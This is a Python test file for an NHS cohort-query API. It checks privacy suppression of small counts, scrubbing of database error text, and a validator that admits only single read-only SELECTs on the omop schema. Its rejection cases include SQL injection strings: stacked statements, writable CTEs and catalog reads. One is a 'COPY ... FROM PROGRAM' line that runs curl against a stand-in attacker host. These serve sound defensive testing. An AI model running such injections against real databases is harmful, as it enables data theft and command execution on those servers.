# Copyright (c) Guy's and St Thomas' NHS Foundation Trust & King's College London
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#     http://www.apache.org/licenses/LICENSE-2.0
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
#

from pathlib import Path
from unittest.mock import MagicMock, patch

import pandas as pd
import pytest
import sqlglot
from fastapi import HTTPException
from psycopg2 import errors as pg_errors
from sqlalchemy import create_engine, text
from sqlalchemy.exc import DBAPIError, SQLAlchemyError
from sqlglot import exp

from data_access_api.db.backend import get_backend
from data_access_api.routers.schema import CohortQueryInput
from data_access_api.services.cohort import (
    _ALLOWED_FUNCTION_NODES,
    _ALLOWED_NODES,
    _ALLOWED_SYNTAX_NODES,
    ALLOWED_SCHEMA,
    DUPLICATE_ACCESSION_ROWS_DETAIL,
    INVALID_QUERY,
    MAX_QUERY_LENGTH,
    OTHER_LABEL,
    REFUSAL_HEADER,
    UNCOUNTABLE_SUBJECTS_DETAIL,
    _check_emitted,
    _read_frame,
    count_distinct_subjects,
    get_age_distribution,
    get_modality_distribution,
    get_records,
    get_sex_distribution,
    get_statistics,
    keep_imaging_accessions,
    make_other_category,
    require_one_row_per_study,
    require_subject_column,
    validate_query,
)
from data_access_api.services.query_cache import clear_cache
from tests.conftest import engine_returning
from tests.db.test_backend import make_snowflake


@pytest.fixture(autouse=True)
def _clear_query_cache():
    """Clear the query cache before each test to prevent cross-test interference."""
    clear_cache()
    yield
    clear_cache()


@pytest.fixture
def mock_df():
    # This DataFrame mimics what you expect from the real query
    return pd.DataFrame(
        {
            "modality": ["CT"] * 21,
            "manufacturer": ["GE", "Siemens"] * 10 + ["GE"],
            "accession_id": [f"id_{i}" for i in range(21)],
        }
    )


@pytest.fixture
def mock_df_below_threshold():
    # Smaller dataset for threshold test
    return pd.DataFrame(
        {
            "modality": ["CT", "XR"],
            "manufacturer": ["Discovery", "Discovery"],
            "accession_id": ["id_1", "id_2"],
        }
    )


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics(mock_read_sql, mock_df):
    """
    Test the get_statistics function.
    """
    # Accession-only frame, so the one read_sql call is the subject lookup: 21 rows, 21 people.
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [21]})

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="1",
        query_name="query_1",
        query="SELECT * FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    stats = get_statistics(mock_df, query_input, threshold=10)

    # Check the record count
    assert stats.record_count == 21
    # The patient count travels beside it, here resolved through the accessions.
    assert stats.subject_count == 21
    # An above-threshold count is a genuine result, not privacy-suppressed.
    assert stats.suppressed is False


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_below_threshold(mock_read_sql, mock_df_below_threshold):
    """Below-threshold returns ``record_count=0`` with empty data.

    Privacy suppression is a normal outcome, not an error; raising HTTPException
    here previously caused trust-api to skip reporting back to the hub, leaving
    the per-trust UI status stuck on "running".
    """
    mock_read_sql.return_value = pd.DataFrame({"subject_count": [2]})

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="2",
        query_name="query_2",
        query="SELECT * FROM omop.image_occurrence WHERE omop.image_occurrence.manufacturer = 'Discovery'",
        trust_id="mock_trust",
    )
    stats = get_statistics(mock_df_below_threshold, query_input, threshold=10)
    assert stats.record_count == 0
    assert stats.subject_count == 0
    assert stats.data == []
    assert stats.query_id == "2"
    assert stats.trust_id == "mock_trust"
    # Below-threshold count is privacy-suppressed; the flag drives the UI's "below-threshold"
    # chip (a genuine zero is suppressed the same way, so it reveals no membership) (#519).
    assert stats.suppressed is True


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_fails_global_threshold(mock_read_sql):
    """Record count above caller threshold but below the configured threshold also returns 0.

    The configured ``COHORT_QUERY_THRESHOLD`` (10 by default) is a floor: a caller passing a
    lower value cannot weaken suppression.
    """
    # Create a dataframe with 8 records (between 5 and 10)
    mock_df_medium = pd.DataFrame(
        {
            "modality": ["CT"] * 8,
            "manufacturer": ["GE"] * 8,
            "accession_id": [f"id_{i}" for i in range(8)],
        }
    )

    mock_read_sql.return_value = pd.DataFrame({"subject_count": [8]})

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="3",
        query_name="query_3",
        query="SELECT * FROM omop.image_occurrence",
        trust_id="mock_trust",
    )

    # Pass a low threshold (5): on its own 8 would clear it, but the configured floor of 10
    # is applied underneath, so 8 < 10 suppresses.
    stats = get_statistics(mock_df_medium, query_input, threshold=5)
    assert stats.record_count == 0
    assert stats.data == []
    assert stats.suppressed is True


@patch("data_access_api.services.cohort._read_frame")
def test_get_statistics_genuine_zero_is_suppressed(mock_read_sql):
    """Privacy regression: a genuine zero match is suppressed IDENTICALLY to a small
    below-threshold count (``record_count=0``, ``suppressed=True``). Distinguishing the two
    would leak that >=1 patient matched a narrow query — keep this bit closed (#519,
    security review)."""
    mock_df_empty = pd.DataFrame({"modality": [], "manufacturer": [], "accession_id": []})
    mock_read_sql.return_value = mock_df_empty

    query_input = CohortQueryInput(
        encrypted_project_id="my_project",
        query_id="4",
        query_name="query_4",
        query="SELECT * FROM omop.image_occurrence WHERE 1 = 0",
        trust_id="mock_trust",
    )

    stats = get_statistics(mock_df_empty, query_input, threshold=10)
    assert stats.record_count == 0
    assert stats.data == []
    assert stats.suppressed is True


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_use_cache_false_bypasses_a_poisoned_cache(mock_read_sql):
    """Snapshot creation must freeze LIVE OMOP: a cached frame (e.g. from the statistics
    run at submission) is skipped when use_cache=False, and the fresh read replaces it."""
    import pandas as pd

    from data_access_api.services.cohort import get_records
    from data_access_api.services.query_cache import get_cached_result, set_cached_result

    query = "SELECT person_id FROM omop.person"
    stale = pd.DataFrame({"person_id": [1, 2]})
    fresh = pd.DataFrame({"person_id": [1]})  # a person was removed from OMOP since
    set_cached_result(query, stale)
    mock_read_sql.return_value = fresh

    result = get_records(query, use_cache=False)

    pd.testing.assert_frame_equal(result, fresh)
    mock_read_sql.assert_called_once()
    # The fresh read updates the cache, so subsequent cached reads see the new state too.
    pd.testing.assert_frame_equal(get_cached_result(query), fresh)


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_serves_cache_by_default(mock_read_sql):
    """Default behaviour is unchanged: a cached frame short-circuits the database read."""
    import pandas as pd

    from data_access_api.services.cohort import get_records
    from data_access_api.services.query_cache import set_cached_result

    query = "SELECT person_id FROM omop.person"
    cached = pd.DataFrame({"person_id": [1, 2]})
    set_cached_result(query, cached)

    result = get_records(query)

    pd.testing.assert_frame_equal(result, cached)
    mock_read_sql.assert_not_called()


def _pg(cls, msg):
    """A psycopg error of ``cls`` carrying ``msg`` as its text."""
    err = cls()
    err.args = (msg,)
    return err


def _dbapi_error(orig):
    """The DBAPIError SQLAlchemy raises for ``orig``."""
    return DBAPIError("statement", "params", orig)


@pytest.mark.parametrize(
    ("pg_cls", "message", "query", "expected"),
    [
        (
            pg_errors.UndefinedTable,
            'relation "missing_table" does not exist',
            "SELECT * FROM omop.missing_table",
            "The table 'missing_table' does not exist",
        ),
        (
            pg_errors.UndefinedColumn,
            'column "missing_column" does not exist',
            "SELECT missing_column FROM omop.test_table",
            "The column 'missing_column' does not exist",
        ),
    ],
    ids=["table", "column"],
)
@patch("data_access_api.services.cohort._read_frame")
def test_get_records_undefined_identifier_error(mock_read_sql, pg_cls, message, query, expected):
    """An UndefinedTable / UndefinedColumn error names the missing identifier."""
    mock_read_sql.side_effect = _dbapi_error(_pg(pg_cls, message))

    with pytest.raises(HTTPException, match=expected):
        get_records(query)


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_other_dbapi_error(mock_read_sql):
    """
    Test get_records with other DBAPIError (not UndefinedTable or UndefinedColumn).
    """
    # Create a generic postgres error
    mock_pg_error = Exception("some database error")

    # Create mock DBAPIError with the postgres error as orig
    mock_dbapi_error = DBAPIError("statement", "params", mock_pg_error)
    mock_dbapi_error.orig = mock_pg_error

    mock_read_sql.side_effect = mock_dbapi_error

    query = "SELECT * FROM omop.test_table"

    # S-8: error details are category-only — raw psycopg text never reaches the
    # HTTPException body (which the hub forwards to every project member via
    # the cohort UI).
    with pytest.raises(HTTPException) as exc_info:
        get_records(query)
    assert exc_info.value.detail == "query_failed"
    assert "some database error" not in str(exc_info.value.detail)


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_sqlalchemy_error(mock_read_sql):
    """SQLAlchemy errors collapse to ``internal_error`` — the raw text
    (which can include connection strings, pool internals) is not returned.
    """
    mock_sqlalchemy_error = SQLAlchemyError("SQLAlchemy connection error")
    mock_read_sql.side_effect = mock_sqlalchemy_error

    query = "SELECT * FROM omop.test_table"

    with pytest.raises(HTTPException) as exc_info:
        get_records(query)
    assert exc_info.value.detail == "internal_error"
    assert "SQLAlchemy connection error" not in str(exc_info.value.detail)


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_generic_exception(mock_read_sql):
    """Any other exception collapses to ``internal_error`` — defence in depth
    against a future code path that lets a row value bubble up via ``str(e)``.
    """
    mock_read_sql.side_effect = Exception("Unexpected error with row value 12345")

    query = "SELECT * FROM omop.test_table"

    with pytest.raises(HTTPException) as exc_info:
        get_records(query)
    assert exc_info.value.detail == "internal_error"
    assert "12345" not in str(exc_info.value.detail)


@pytest.mark.parametrize(
    ("pg_cls", "query", "expected"),
    [
        (pg_errors.UndefinedTable, "SELECT * FROM omop.missing_table", "The table does not exist."),
        (pg_errors.UndefinedColumn, "SELECT missing_column FROM omop.test_table", "The column does not exist."),
    ],
    ids=["table", "column"],
)
@pytest.mark.parametrize("extracted", [None, "unknown"])
@patch("data_access_api.db.backend.extract_missing_identifier")
@patch("data_access_api.services.cohort._read_frame")
def test_get_records_undefined_identifier_with_extraction_failure(
    mock_read_sql, mock_extract, extracted, pg_cls, query, expected
):
    """A name that cannot be extracted from the error is not echoed: the detail stays generic."""
    mock_extract.return_value = extracted
    mock_read_sql.side_effect = _dbapi_error(_pg(pg_cls, "malformed error message"))

    with pytest.raises(HTTPException) as exc_info:
        get_records(query)
    assert exc_info.value.status_code == 400
    assert exc_info.value.detail == expected


# Stands in for a value the database read from a row and quoted in its error message.
_ROW_MARKER = "ROWMARK7"


@pytest.mark.parametrize(
    ("pg_cls", "message", "expected_status", "expected_detail"),
    [
        (pg_errors.UndefinedTable, f'relation "{_ROW_MARKER}" does not exist', 400, "The table does not exist."),
        (pg_errors.UndefinedColumn, f'column "{_ROW_MARKER}" does not exist', 400, "The column does not exist."),
        (
            pg_errors.InvalidTextRepresentation,
            f'invalid input syntax for type integer: "{_ROW_MARKER}"',
            500,
            "query_failed",
        ),
    ],
    ids=["undefined-table", "undefined-column", "invalid-text"],
)
@patch("data_access_api.services.cohort._read_frame")
def test_get_records_keeps_driver_text_out_of_the_response_and_the_log(
    mock_read_sql, caplog, pg_cls, message, expected_status, expected_detail
):
    """A name or value the driver reports that the query does not reference is never repeated.

    The query names ``omop.person`` and its columns, not the marker, so the marker can only have
    come from the data. The log line carries the error class, and the exception that reaches the
    caller no longer chains to the driver error, so a traceback logged later cannot print it.
    """
    mock_read_sql.side_effect = _dbapi_error(_pg(pg_cls, message))

    with caplog.at_level("DEBUG"), pytest.raises(HTTPException) as exc_info:
        get_records(f'SELECT person_id, person_source_value AS "{_ROW_MARKER}" FROM omop.person')

    assert exc_info.value.status_code == expected_status
    assert exc_info.value.detail == expected_detail
    assert exc_info.value.__cause__ is None
    assert exc_info.value.__suppress_context__ is True
    assert _ROW_MARKER not in caplog.text
    assert pg_cls.__name__ in caplog.text


@pytest.mark.parametrize(
    "error",
    [
        SQLAlchemyError(f"connection lost while reading {_ROW_MARKER}"),
        ValueError(f"could not convert {_ROW_MARKER}"),
    ],
    ids=["sqlalchemy", "generic"],
)
@patch("data_access_api.services.cohort._read_frame")
def test_get_records_logs_the_class_of_any_other_failure(mock_read_sql, caplog, error):
    """Errors that are not driver errors are logged by class too; their text can hold the same values."""
    mock_read_sql.side_effect = error

    with caplog.at_level("DEBUG"), pytest.raises(HTTPException) as exc_info:
        get_records("SELECT person_id FROM omop.person")

    assert exc_info.value.detail == "internal_error"
    assert exc_info.value.__cause__ is None
    assert _ROW_MARKER not in caplog.text


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_logs_the_sqlstate_when_the_driver_reports_one(mock_read_sql, caplog):
    """The SQLSTATE is a fixed code, so an operator can still tell a bad cast from a timeout."""

    class DriverError(Exception):
        pgcode = "22P02"

    mock_read_sql.side_effect = _dbapi_error(DriverError(f'invalid input syntax: "{_ROW_MARKER}"'))

    with caplog.at_level("ERROR"), pytest.raises(HTTPException):
        get_records("SELECT person_id FROM omop.person")

    assert "DriverError, SQLSTATE 22P02" in caplog.text
    assert _ROW_MARKER not in caplog.text


@pytest.mark.parametrize(
    ("pg_cls", "message", "query"),
    [
        # Named in the query, but as an alias and a string, never as a table.
        (
            pg_errors.UndefinedTable,
            'relation "nhs_number" does not exist',
            "SELECT person_id AS nhs_number FROM omop.person WHERE person_source_value = 'nhs_number'",
        ),
        # A column of that name is not a table of that name.
        (pg_errors.UndefinedTable, 'relation "person_id" does not exist', "SELECT person_id FROM omop.person"),
        # A table of that name is not a column of that name.
        (pg_errors.UndefinedColumn, 'column "person" does not exist', "SELECT person_id FROM omop.person"),
        # Only the trailing parts of a reference match: a longer name than the query wrote does not.
        (pg_errors.UndefinedTable, 'relation "other.omop.person" does not exist', "SELECT 1 FROM omop.person"),
    ],
    ids=["alias-and-literal", "column-as-table", "table-as-column", "longer-name"],
)
@patch("data_access_api.services.cohort._read_frame")
def test_get_records_echoes_a_name_only_where_the_query_references_it(mock_read_sql, pg_cls, message, query):
    """Appearing somewhere in the query text is not enough: it must be a reference of that kind."""
    mock_read_sql.side_effect = _dbapi_error(_pg(pg_cls, message))

    with pytest.raises(HTTPException) as exc_info:
        get_records(query)

    assert exc_info.value.status_code == 400
    assert exc_info.value.detail in {"The table does not exist.", "The column does not exist."}


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_does_not_echo_a_name_for_the_services_own_sql(mock_read_sql):
    """FLIP's own statistics SQL is not the submitter's: nothing about it is echoed."""
    mock_read_sql.side_effect = _dbapi_error(_pg(pg_errors.UndefinedTable, 'relation "omop.person" does not exist'))

    with pytest.raises(HTTPException) as exc_info:
        get_records(text("SELECT 1 FROM omop.person"))

    assert exc_info.value.detail == "The table does not exist."


# Execution: only what was validated reaches the server.


@pytest.mark.parametrize(
    "query",
    [
        "SELECT person_id FROM omop.person; SET statement_timeout = 0; COMMIT",
        "SELECT person_id FROM omop.person; SELECT pg_sleep(5)",
        "SET statement_timeout = 0",
        "CREATE TEMP TABLE t AS SELECT 1",
        "SELECT rolname FROM pg_catalog.pg_roles",
        r"SELECT e'a\' AS person_id, ' FROM pg_authid --' AS y FROM omop.person",
    ],
    ids=["stacked-set-commit", "stacked-select", "not-a-select", "temp-table", "outside-omop", "escape-string"],
)
@patch("data_access_api.services.cohort._read_frame")
def test_get_records_executes_nothing_the_server_would_read_as_more_than_one_select(mock_read_sql, query):
    """Checked at the point of execution, with PostgreSQL's parser, whoever built the string."""
    with pytest.raises(HTTPException) as exc_info:
        get_records(query, use_cache=False)

    assert exc_info.value.status_code == 400
    mock_read_sql.assert_not_called()


@patch("data_access_api.services.cohort._read_frame")
def test_get_records_sends_cohort_sql_without_a_parameter_collection(mock_read_sql):
    """Given one, the driver formats the text: a ``%`` in a literal would be read as a parameter."""
    mock_read_sql.return_value = pd.DataFrame({"person_id": [1]})

    get_records("SELECT person_id FROM omop.person WHERE person_source_value LIKE '100%'", use_cache=False)
    get_records(text("SELECT 1 FROM omop.person WHERE person_id IN :ids"), params={"ids": [1]}, use_cache=False)

    cohort_engine, own_engine = (call.args[1] for call in mock_read_sql.call_args_list)
    assert cohort_engine.get_execution_options()["no_parameters"] is True
    assert "no_parameters" not in own_engine.get_execution_options()


def test_cohort_sql_reaches_the_driver_as_one_argument():
    """End to end through SQLAlchemy on a real (SQLite) engine: the cursor gets the text alone."""
    engine = create_engine("sqlite://")
    seen = []
    without_parameters = engine.dialect.do_execute_no_params
    engine.dialect.do_execute_no_params = lambda cursor, statement, context=None: (
        seen.append(statement),
        without_parameters(cursor, statement, context),
    )
    query = "SELECT '100%' AS a, '%(x)s' AS b, '%s' AS c"
    backend = MagicMock()
    backend.reject_statement.return_value = None
    backend.normalise_columns.side_effect = lambda df: df

    with (
        patch("data_access_api.services.cohort.get_engine", return_value=engine),
        patch("data_access_api.services.cohort.get_backend", return_value=backend),
    ):
        df = get_records(query, use_cache=False)

    assert seen == [query]
    assert df.iloc[0].tolist() == ["100%", "%(x)s", "%s"]
    backend.reject_statement.assert_called_once_with(query)


@pytest.mark.parametrize("column", ["person_id", "PERSON_ID"], ids=["postgres", "snowflake"])
@pytest.mark.parametrize("person_id", [1234567890123456789, 12345678901234567891], ids=["bigint", "above-int64"])
def test_a_large_person_id_stays_exact_beside_a_null(person_id, column):
    """As float64 the two neighbouring ids would be one person, and neither the true one."""
    rows = [(person_id, "a"), (person_id + 1, "b"), (None, "c")]
    backend = make_snowflake() if column.isupper() else get_backend()
    with (
        patch("data_access_api.services.cohort.get_engine", return_value=engine_returning([column, "label"], rows)),
        patch("data_access_api.services.cohort.get_backend", return_value=backend),
    ):
        df = get_records("SELECT person_id, label FROM omop.person")
        cached = get_records("SELECT person_id, label FROM omop.person")

    for frame in (df, cached):
        assert frame["person_id"].tolist() == [person_id, person_id + 1, None]
        assert count_distinct_subjects(frame) == 2


def test_only_a_person_id_holding_a_null_differs_from_the_pandas_frame():
    """Every other column, and a person_id without a NULL, has the dtype ``pd.read_sql_query`` gives it."""
    engine = create_engine("sqlite://")
    rows = "SELECT 1 AS person_id, 1 AS n, 1.5 AS f, 'a' AS s, 1 AS whole, NULL AS empty"
    with_null = f"{rows} UNION ALL SELECT NULL, NULL, NULL, NULL, 2, NULL"

    pd.testing.assert_frame_equal(_read_frame(rows, engine), pd.read_sql_query(rows, engine))
    df, pandas_df = _read_frame(with_null, engine), pd.read_sql_query(with_null, engine)
    assert df["person_id"].tolist() == [1, None]
    assert pandas_df["n"].dtype == "float64"
    pd.testing.assert_frame_equal(df.drop(columns="person_id"), pandas_df.drop(columns="person_id"))


def test_a_repeated_person_id_column_is_exact_in_each_copy():
    """``SELECT *`` over a join can return the column twice."""
    person_id = 1234567890123456789

    df = _read_frame("SELECT", engine_returning(["person_id"] * 2, [(person_id, None), (None, person_id)]))

    assert df.iloc[:, 0].tolist() == [person_id, None]
    assert df.iloc[:, 1].tolist() == [None, person_id]


@pytest.mark.parametrize("chart", [get_age_distribution, get_sex_distribution])
@pytest.mark.parametrize("dtype", ["float64", object])
@patch("data_access_api.services.cohort.get_records")
def test_a_null_person_id_does_not_blank_a_chart(mock_get_records, chart, dtype):
    """The other patients are still looked up."""
    mock_get_records.return_value = pd.DataFrame({"age_group": [40], "sex": ["F"], "count": [2]})

    result = chart(pd.DataFrame({"person_id": pd.Series([1, None, 2], dtype=dtype)}))

    assert mock_get_records.call_args.kwargs["params"] == {"person_ids": [1, 2]}
    assert [row["count"] for row in result["results"]] == [2]


# Tests for validate_query
#
# DDL/DML keyword filtering is intentionally not asserted here: data-access-api
# connects as data_analyst_reader (see trust/omop-db/files/create_readonly_users.sql),
# a Postgres role that is never granted INSERT/UPDATE/DELETE/TRUNCATE/CREATE and has
# them explicitly REVOKEd. Writes are rejected at the database layer; validate_query
# only enforces structural rules that the DB role cannot enforce on its own. Note the
# role bounds writes, and reads only within the omop schema — a grant applied by the
# omop-db IMAGE's copy of that file on both deployment paths (FLIP#904), which an
# older image tag would not carry, and which withholds nothing in pg_catalog. That is
# why the schema pinning in rule 5 is a barrier in its own right and is asserted
# thoroughly below.


@pytest.mark.parametrize(
    "query",
    [
        "SELECT * FROM omop.test_table",
        "SELECT * FROM omop.person",
        "SELECT * FROM omop.person LIMIT 10",
        "SELECT * FROM omop.person LIMIT 10 OFFSET 5",
        "SELECT person_id FROM omop.person WHERE person_id > 0 ORDER BY person_id",
        "WITH p AS (SELECT * FROM omop.person) SELECT * FROM p",
        "SELECT * FROM omop.person UNION SELECT * FROM omop.person",
        # Single trailing semicolon is allowed — it doesn't introduce a second statement.
        "SELECT * FROM omop.person;",
    ],
)
def test_validate_query_accepts_well_formed_select(query: str):
    """Plain SELECT (with or without omop qualification, CTE, or UNION) is accepted.

    Asserts the emit contract, not just truthiness: the return value is the query
    re-emitted from the validated AST, and it is what callers hand to the engine — so
    it must be a non-empty string that still parses back to a SELECT-shaped statement.
    """
    emitted = validate_query(query)

    assert isinstance(emitted, str)
    assert emitted.strip()
    # A trailing semicolon in the input must not survive into the emitted SQL, which is
    # composed into a subquery by /cohort/accession-ids.
    assert ";" not in emitted

    reparsed = sqlglot.parse(emitted, read="postgres")
    assert len(reparsed) == 1
    assert isinstance(reparsed[0], (exp.Select, exp.Union, exp.Intersect, exp.Except))


@pytest.mark.parametrize(
    "query",
    [
        # ParseError shape: incomplete FROM list — sqlglot raises ParseError.
        "SELECT FROM",
        "SELECT * FROM",
        # TokenError shape: unterminated string literal — sqlglot raises TokenError.
        # Both ParseError and TokenError inherit from SqlglotError; the validator
        # catches the parent so a tokenizer failure can't bubble up as a 500.
        "SELECT 'unterminated",
        # Junk that doesn't even start as a statement.
        "@#$%^&*",
    ],
)
def test_validate_query_rejects_unparseable_input(query: str):
    """sqlglot's parse / tokenize failures both surface as a 400 with a parse-error detail."""
    with pytest.raises(HTTPException, match="Could not parse SQL query"):
        validate_query(query)


def test_validate_query_rejects_garbage_that_parses_as_non_select():
    """Garbage that sqlglot loosely parses (e.g. ``INVALID SQL`` → Alias) still must be rejected."""
    with pytest.raises(HTTPException, match="Only SELECT statements are allowed"):
        validate_query("INVALID SQL")


@pytest.mark.parametrize(
    "query",
    [
        "WITH x AS (DELETE FROM omop.person RETURNING *) SELECT * FROM x",
        "WITH x AS (INSERT INTO omop.person (person_id) VALUES (1) RETURNING *) SELECT * FROM x",
        "WITH x AS (UPDATE omop.person SET person_id = 1 RETURNING *) SELECT * FROM x",
        # Nested one level deeper — the walk must reach it, not just the top-level CTE list.
        "WITH x AS (WITH y AS (DELETE FROM omop.person RETURNING *) SELECT * FROM y) SELECT * FROM x",
    ],
)
def test_validate_query_rejects_data_modifying_cte(query: str):
    """Postgres allows a writable CTE, and sqlglot parses the whole thing as a top-level
    ``Select`` — so the SELECT-shape check alone lets it through. The walk must catch it.

    Defence in depth rather than the only barrier: ``data_analyst_reader`` has no write
    grant, so Postgres would reject these too. But the validator claims to reject writes,
    and it should actually do so.
    """
    with pytest.raises(HTTPException, match="Data-modifying statements are not allowed"):
        validate_query(query)


def test_validate_query_still_accepts_read_only_cte():
    """The DML walk must not catch an ordinary read-only CTE."""
    assert validate_query("WITH p AS (SELECT * FROM omop.person) SELECT * FROM p")


@pytest.mark.parametrize(
    "query",
    [
        "SELECT * INTO newtbl FROM omop.person",
        # Nested inside a CTE body — the walk must reach it there too.
        "WITH x AS (SELECT * INTO t FROM omop.person) SELECT * FROM x",
    ],
)
def test_validate_query_rejects_select_into(query: str):
    """``SELECT ... INTO`` is ``CREATE TABLE AS`` in Postgres but parses as a plain ``Select``.

    It satisfies the SELECT-shape check and carries no INSERT/UPDATE/DELETE/MERGE node, so only
    the ``exp.Into`` entry in ``_DATA_MODIFYING_TYPES`` rejects it structurally. Without that,
    the write reached the engine and failed as an opaque permission error instead of the clear
    400 the docstring promises (plain ``CREATE TABLE AS`` is already caught by the shape check).
    """
    with pytest.raises(HTTPException, match="Data-modifying statements are not allowed"):
        validate_query(query)


@pytest.mark.parametrize(
    "query",
    [
        "",  # empty input → sqlglot returns [None]
        "   ",  # whitespace only → [None]
        "; ;",  # multiple Nones
        "SELECT 1; ;",  # valid statement followed by stray semicolon → [Select, None]
        "; SELECT 1",  # leading stray semicolon → [None, Select]
    ],
)
def test_validate_query_rejects_empty_or_partial_statements(query: str):
    """Empty input and stray semicolons must be rejected.

    Without the ``statements[0] is None`` guard, ``SELECT 1; ;`` would slip past
    the count check because the trailing ``None`` was filtered out.
    """
    with pytest.raises(HTTPException, match="Exactly one SQL statement is allowed per request"):
        validate_query(query)


def test_validate_query_rejects_query_stacking():
    """Multiple SELECT statements per request are rejected."""
    with pytest.raises(HTTPException, match="Exactly one SQL statement is allowed per request"):
        validate_query("SELECT 1; SELECT 2")


def test_validate_query_rejects_oversized_query():
    """Pathologically large queries are rejected before sqlglot starts work.

    DoS guard: parse cost grows with input size, so cap the input length up front.
    """
    oversized = "SELECT 'x" + ("a" * (MAX_QUERY_LENGTH + 100)) + "' FROM omop.person"
    assert len(oversized) > MAX_QUERY_LENGTH
    with pytest.raises(HTTPException, match="exceeds maximum length"):
        validate_query(oversized)


@pytest.mark.parametrize(
    "query",
    [
        "DROP TABLE test_table",
        "DELETE FROM omop.person",
        "UPDATE omop.person SET person_id = 1",
        "INSERT INTO omop.person VALUES (1)",
        "CREATE TABLE foo (id int)",
        "ALTER TABLE omop.person ADD COLUMN col int",
        "TRUNCATE omop.person",
        # COPY and EXPLAIN are named by rule 3 of the validate_query docstring but were
        # previously untested. sqlglot parses them successfully — to exp.Copy and to the
        # catch-all exp.Command respectively — so neither is caught by the parse step; both
        # are rejected purely because the allowlist admits only SELECT-shaped top-level nodes.
        "COPY (SELECT 1) TO STDOUT",
        "COPY omop.person FROM PROGRAM 'curl attacker.example'",
        "EXPLAIN SELECT * FROM omop.person",
    ],
)
def test_validate_query_rejects_non_select_statements(query: str):
    """
    Non-SELECT statements are rejected at the API layer even though Postgres
    rejects them too — data_analyst_reader has no DDL/DML privileges.

    The COPY and EXPLAIN cases are characterisation tests: they lock in behaviour the
    allowlist already provides, so a future widening of ``_ALLOWED_QUERY_TYPES`` that let
    either through fails here rather than silently contradicting the docstring.
    """
    with pytest.raises(HTTPException, match="Only SELECT statements are allowed"):
        validate_query(query)


@pytest.mark.parametrize(
    "query",
    [
        "SELECT * FROM pg_catalog.pg_tables",
        "SELECT * FROM information_schema.tables",
        "SELECT * FROM information_schema.columns",
        "SELECT * FROM pg_catalog.pg_class",
        "SELECT * FROM omop.person UNION SELECT table_name, NULL FROM information_schema.tables",
        "SELECT (SELECT table_name FROM information_schema.tables LIMIT 1) FROM omop.person",
    ],
)
def test_validate_query_rejects_non_omop_schemas(query: str):
    """
    Postgres grants SELECT on information_schema and pg_catalog to role
    public by default, so the API must reject these references itself.
    Subqueries and UNION arms are walked too.
    """
    with pytest.raises(HTTPException, match="is not accessible"):
        validate_query(query)


def test_validate_query_rejects_cross_database_references():
    """A three-part reference hides the real catalog from the schema check.

    ``otherdb.omop.person`` parses with db=omop, so the schema comparison passes and only the
    ``catalog`` arg reveals it. Postgres has no cross-database references, so there is no
    legitimate reason to send one.
    """
    with pytest.raises(HTTPException, match="Cross-database table references are not allowed"):
        validate_query("SELECT * FROM otherdb.omop.person")


def test_validate_query_rejects_empty_schema_slot_cleanly():
    """``otherdb..person`` parses with catalog=otherdb and a bare-``str`` empty ``db``.

    Reading ``.name`` on that ``str`` used to raise AttributeError — an unhandled exception
    from the security validator, surfaced as a 500. The catalog check runs first now, so the
    shape gets the rejection that actually describes it.
    """
    with pytest.raises(HTTPException, match="Cross-database table references are not allowed"):
        validate_query("SELECT * FROM otherdb..person")


def test_validate_query_fails_closed_when_the_validator_crashes(monkeypatch):
    """Any non-HTTPException escaping the validation pass must become a clean 400.

    The validator feeds adversarial input through a third-party parser; a shape it mishandles
    must reject in-hand rather than surface as a 500. Escaping would also skip the re-emit at
    the end of the pass, so failing closed here loses nothing.
    """

    def _boom(*args, **kwargs):
        raise RuntimeError("parser surprise")

    monkeypatch.setattr("data_access_api.services.cohort.normalize_identifiers", _boom)
    with pytest.raises(HTTPException, match="Could not validate query"):
        validate_query("SELECT * FROM omop.person")


@pytest.mark.parametrize(
    "query",
    [
        'SELECT * FROM "OMOP".person',
        'SELECT * FROM "Omop".person',
        'SELECT person_id FROM omop.person UNION SELECT person_id FROM "OMOP".person',
    ],
)
def test_validate_query_rejects_a_quoted_schema_that_is_not_omop(query: str):
    """Postgres holds ``"OMOP"`` distinct from ``omop``, so the schema check must not fold it.

    Quoted identifiers survive ``normalize_identifiers`` with their case intact -- that is what
    makes the CTE exemption agree with the engine. Lowering the schema name before the allowlist
    comparison undid it here: ``"OMOP"`` compared equal to ``omop``, passed, and was emitted
    untouched, so the validator approved one schema while the engine read another.
    """
    with pytest.raises(HTTPException, match="is not accessible"):
        validate_query(query)


def test_validate_query_allows_a_quoted_omop_schema():
    """The rejection above is about case, not quoting -- ``"omop"`` binds to the allowed schema."""
    emitted = validate_query('SELECT * FROM "omop".person')

    assert "omop.person" in emitted


@pytest.mark.parametrize(
    ("query", "expected_fragment"),
    [
        # Postgres searches pg_catalog implicitly and first, so dropping the schema qualifier
        # reached the catalog no matter what search_path was set to (FLIP#879).
        ("SELECT * FROM pg_class", "omop.pg_class"),
        ("SELECT relname FROM pg_tables", "omop.pg_tables"),
        ("SELECT rolname FROM pg_roles", "omop.pg_roles"),
        # Ordinary unqualified cohort references are pinned the same way, not rejected.
        ("SELECT * FROM person", "omop.person"),
        # The walk covers every arm, not just the first table.
        ("SELECT * FROM omop.person UNION SELECT relname, NULL FROM pg_class", "omop.pg_class"),
        ("SELECT (SELECT relname FROM pg_class LIMIT 1) FROM omop.person", "omop.pg_class"),
        ("SELECT * FROM omop.person p JOIN visit_occurrence v ON p.person_id = v.person_id", "omop.visit_occurrence"),
    ],
)
